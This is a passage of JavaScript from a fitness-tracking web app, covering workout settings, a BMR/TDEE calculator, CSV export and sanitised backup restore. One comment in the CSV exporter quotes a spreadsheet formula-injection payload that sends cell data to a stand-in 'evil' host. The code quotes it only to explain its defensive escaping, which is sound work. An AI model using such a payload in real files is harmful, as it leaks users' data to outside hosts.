  if (key === 'alarm' || key === 'flash' && val) ring();
  else if (key === 'voice' && val) speak('Next: Bench Press, set 3');
  else if (key === 'haptics' && val || key === 'hapticLevel') cue('alarm');
  else if (key === 'countdown' && val) [0, 1, 2].forEach((i) => setTimeout(() => cue('tick'), i * 400));
  else if (key !== 'sound' || val) cue('setDone');
};
window.setVolume = (v, done) => { state.settings.volume = Math.min(100, Math.max(10, +v || 80)); applyAudioSettings(); if (done) { save(); cue('go'); } };

window.toggleRestNotify = async () => {
  const turningOn = !state.settings.restNotify;
  if (turningOn) {
    const perm = await requestNotifyPermission();
    if (perm !== 'granted') {
      toast(perm !== 'unsupported' ? 'Notifications are blocked for this site. Allow them in your browser settings, then try again.'
        : _IPHONE ? 'Add Fitness Forge to your Home Screen first. iPhones only allow notifications from there.' : 'This browser does not support notifications.');
      return;
    }
  }
  state.settings.restNotify = turningOn;
  save();
  _soundRedraw();
};

window.saveBMR = () => {
  const ft       = parseInt(document.getElementById('pf-ft')?.value)       || 0;
  const inches   = parseInt(document.getElementById('pf-in')?.value)       || 0;
  const age      = parseInt(document.getElementById('pf-age')?.value)      || 0;
  const sex      = document.getElementById('pf-sex')?.value;
  const activity = document.getElementById('pf-activity')?.value;
  // Bodyweight lives here too: someone who skipped it during onboarding had
  // no way to set it, and the button reported "BMR: null · TDEE: null".
  const wRaw     = parseFloat(document.getElementById('pf-weight')?.value);
  const weight   = wRaw ? Math.round(toStoredWeight(wRaw)) : 0;

  if (!ft || !age || !sex || !activity || !weight) {
    toast('Please fill in height, bodyweight, age, sex, and activity level', { type: 'danger' });
    return;
  }
  if (weight < 60 || weight > 700 || age < 13 || age > 100 || ft < 3 || ft > 8 || inches < 0 || inches > 11) {
    toast('Those numbers look off — check height, bodyweight and age', { type: 'danger' });
    return;
  }

  const heightCm = Math.round((ft * 12 + inches) * 2.54);
  const patches  = { heightFt: ft, heightIn: inches, height: heightCm, age, sex, activityLevel: activity, weight };
  const tmpProfile = { ...state.profile, ...patches };
  const bmr  = calcBMR(tmpProfile);
  const tdee = calcTDEE(bmr, activity);
  const macros = state.profile ? calcMacros(tdee, goalsOf(state.profile), weight, { ...state.profile, weight }) : null;

  updateProfile({ ...patches, bmr, tdee, ...(macros || {}) });

  const btn = document.querySelector('[onclick="saveBMR()"]');
  if (btn) {
    btn.textContent = `✓ Saved! BMR: ${bmr} · TDEE: ${tdee}`;
    btn.style.background = 'var(--forge-green)';
    btn.style.color = 'var(--bg)';
    setTimeout(() => {
      btn.textContent = 'Calculate & Save BMR/TDEE';
      btn.style.background = '';
      btn.style.color = '';
      const el = document.getElementById('page-settings');
      if (el) el.innerHTML = renderSettings();
    }, 2000);
  }
};

window.exportCSV = (type) => {
  // The LOCAL calendar day a timestamp falls on. Slicing the ISO string gives
  // the UTC day, so an 11pm weigh-in in California exported as tomorrow.
  const localDay = (v) => {
    const s = String(v || '');
    if (/^\d{4}-\d{2}-\d{2}$/.test(s)) return s;
    const t = Date.parse(s);
    if (!Number.isFinite(t)) return s.slice(0, 10);
    const d = new Date(t);
    return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`;
  };
  const exporters = {
    food: () => {
      const rows = [['Date','Meal','Name','Calories','Protein','Carbs','Fat']];
      state.nutritionLog.forEach(day => {
        (day.entries || []).forEach(e => {
          rows.push([day.date, e.meal || '', e.name || '', e.calories || 0, e.protein || 0, e.carbs || 0, e.fat || 0]);
        });
      });
      return rows;
    },
    sleep: () => {
      const rows = [['Date','Bedtime','WakeTime','Duration(h)','Quality','Score','Notes']];
      state.sleepLog.forEach(e => {
        rows.push([e.date, e.bedtime, e.wakeTime, e.durationHours, e.quality, e.score, e.notes || '']);
      });
      return rows;
    },
    body: () => {
      // Canonical units (lbs, inches), labelled, so a re-import or a
      // spreadsheet never has to guess which unit a number was in.
      const M = ['chest','waist','hips','leftArm','rightArm','leftThigh','neck'];
      const rows = [['Date','Weight(lbs)','BodyFat(%)', ...M.map((m) => `${m}(in)`), 'Notes']];
      state.bodyLog.forEach(e => {
        rows.push([localDay(e.date), e.weight ?? '', e.bodyFatPct ?? '',
          ...M.map((m) => e.measurements?.[m] ?? ''), e.notes || '']);
      });
      return rows;
    },
    metrics: () => {
      const rows = [['Date','Metric','Value','Unit']];
      state.metricLog.forEach(e => {
        const d = state.metricDefs[e.metric];
        if (d) rows.push([localDay(e.date), d.name, e.value, d.unit]);
      });
      return rows;
    },
    activity: () => {
      const rows = [['Date','Type','Duration(min)','Intensity','Calories','Distance','HR','Notes']];
      state.activityLog.forEach(e => {
        rows.push([e.date, e.type, e.durationMin, e.intensity, e.calories, e.distance ? `${e.distance} mi` : '', e.hr || '', e.notes || '']);
      });
      return rows;
    },
  };
  const rows = exporters[type]?.();
  if (!rows || rows.length <= 1) { toast('No data to export yet', { type: 'danger' }); return; }
  // Quoting is not enough on its own: Excel and Sheets still evaluate a cell
  // whose text begins with =, +, - or @, so an exported note of
  // `=HYPERLINK("http://evil/?"&A1)` runs when the file is opened. Prefixing a
  // single quote makes the spreadsheet treat it as text. Notes are the user's
  // own, but they can also arrive from an imported backup or a third-party CSV.
  const csvCell = (c) => {
    const v = String(c ?? '');
    const safe = /^[=+\-@\t\r]/.test(v) ? `'${v}` : v;
    return `"${safe.replace(/"/g, '""')}"`;
  };
  const csv  = rows.map(r => r.map(csvCell).join(',')).join('\n');
  const blob = new Blob([csv], { type: 'text/csv' });
  const url  = URL.createObjectURL(blob);
  const a    = document.createElement('a');
  a.href = url;
  a.download = `fitness-forge-${type}-${new Date().toISOString().slice(0,10)}.csv`;
  a.click();
  URL.revokeObjectURL(url);
};

// Reduce a restored backup to the shape this app writes. Unknown top-level
// keys are dropped rather than carried along: `__proto__`, `constructor` and
// `prototype` among them, so nothing in a backup can reach Object.prototype
// even if a future loader stops using spread.
const BACKUP_KEYS = [
  'onboarded', 'profile', 'program', 'currentPhase', 'currentWeek',
  'workoutLog', 'sessions', 'cardioLog', 'nutritionLog', 'bodyLog', 'sleepLog',
  'activityLog', 'achievements', 'prs', 'customExercises', 'streak', 'settings',
  'gymProfiles', 'activeGymId', 'goalProgram', 'challenge', 'bodyMapTray',
  'bodyMapSel', 'metricDefs', 'metricLog', 'gamify', 'p500',
  // These four were missing — the list said 'fasting', a key the app never
  // writes — so restoring a backup silently dropped the whole fasting history,
  // any fast in progress, HIIT progress and the Overload rotation.
  'fastingLog', 'activeFast', 'hiitState', 'overloadState',
  'exPrefs', 'exNotes', 'exRest', 'savedWorkouts', 'recoveryAdj', 'myPlans', 'easyWeek', 'gear', 'coach',
];
function sanitizeBackup(parsed) {
  const out = {};
  for (const k of BACKUP_KEYS) {
    if (!Object.prototype.hasOwnProperty.call(parsed, k)) continue;
    out[k] = parsed[k];
  }
  out.prs = pruneIdMap(out.prs);
  out.customExercises = pruneIdMap(out.customExercises);
  for (const [id, ex] of Object.entries(out.customExercises)) {
    const clean = cleanCustomExercise(ex);
    if (clean) out.customExercises[id] = clean; else delete out.customExercises[id];
  }
  out.metricDefs = cleanMetricDefs(out.metricDefs);
  out.metricLog = cleanMetricLog(out.metricLog, out.metricDefs);
  return out;
}

// What is here now is copied first, so a wrong file is not the end of it.
window.restoreText = async (text) => {
  let parsed = null;
  try { parsed = JSON.parse(text); } catch { /* said below */ }
  if (!parsed || typeof parsed !== 'object' || Array.isArray(parsed) || !parsed.onboarded) return toast('That is not a Fitness Forge backup.', { type: 'danger' });
  // A backup is an UNTRUSTED file: it is a thing a user can be sent. Reducing
  // it here means a hostile one is defused before it is stored; the boot scrub
  // in store.js then catches anything an older build left in storage.
  const safe = JSON.stringify(sanitizeBackup(parsed));
  await keepCopy('restore');
  const routes = (Array.isArray(parsed.routes) ? parsed.routes : []).slice(0, 3000).map((x) => ({ id: Number(x?.id), date: String(x?.date || '').slice(0, 40), route: cleanRoute(x?.route) })).filter((x) => Number.isFinite(x.id) && x.route);
  try { localStorage.setItem('fitness_forge_v1', safe); } catch { return toast('There is not enough room to restore that.', { type: 'danger' }); }
  await putRoutes(routes);
  window.location.reload();
};
window.importData = (evt) => {
  const file = evt.target.files?.[0];
  // Clear the picker, or choosing the same file again fires no change event.
  evt.target.value = '';
  if (!file) return;
  const reader = new FileReader();
  reader.onload = (e) => {
    let n = -1;
    try { const p = JSON.parse(e.target.result); if (p?.onboarded) n = Array.isArray(p.workoutLog) ? p.workoutLog.length : 0; } catch { /* not ours */ }
    if (n < 0) return toast('That is not a Fitness Forge backup.', { type: 'danger' });
    _restoring = e.target.result;
    sheet({ id: 'restore-ask', title: 'Restore this backup?', body: `<p>It has ${n} workout${n === 1 ? '' : 's'}; the app has ${(state.workoutLog || []).length} now. It replaces everything here. What you have now is kept as a copy on this device, so you can go back.</p>`, foot: '<button class="btn btn-fire btn-lg w100" onclick="restoreGo()">Restore</button>', onClose: () => { _restoring = null; } });
  };
  reader.readAsText(file);
};
let _restoring = null;
window.restoreGo = () => { if (_restoring) window.restoreText(_restoring); };

window.resetAsk = () => sheet({ id: 'reset-ask', title: 'Delete everything?', body: '<p>Every workout, measurement, note and photo on this device goes, with the copies kept of them. A backup file you saved somewhere else is not touched.</p>', foot: '<button class="btn btn-danger btn-lg w100" onclick="closeSheet(\'reset-ask\');resetProgram()">Delete everything</button>' });
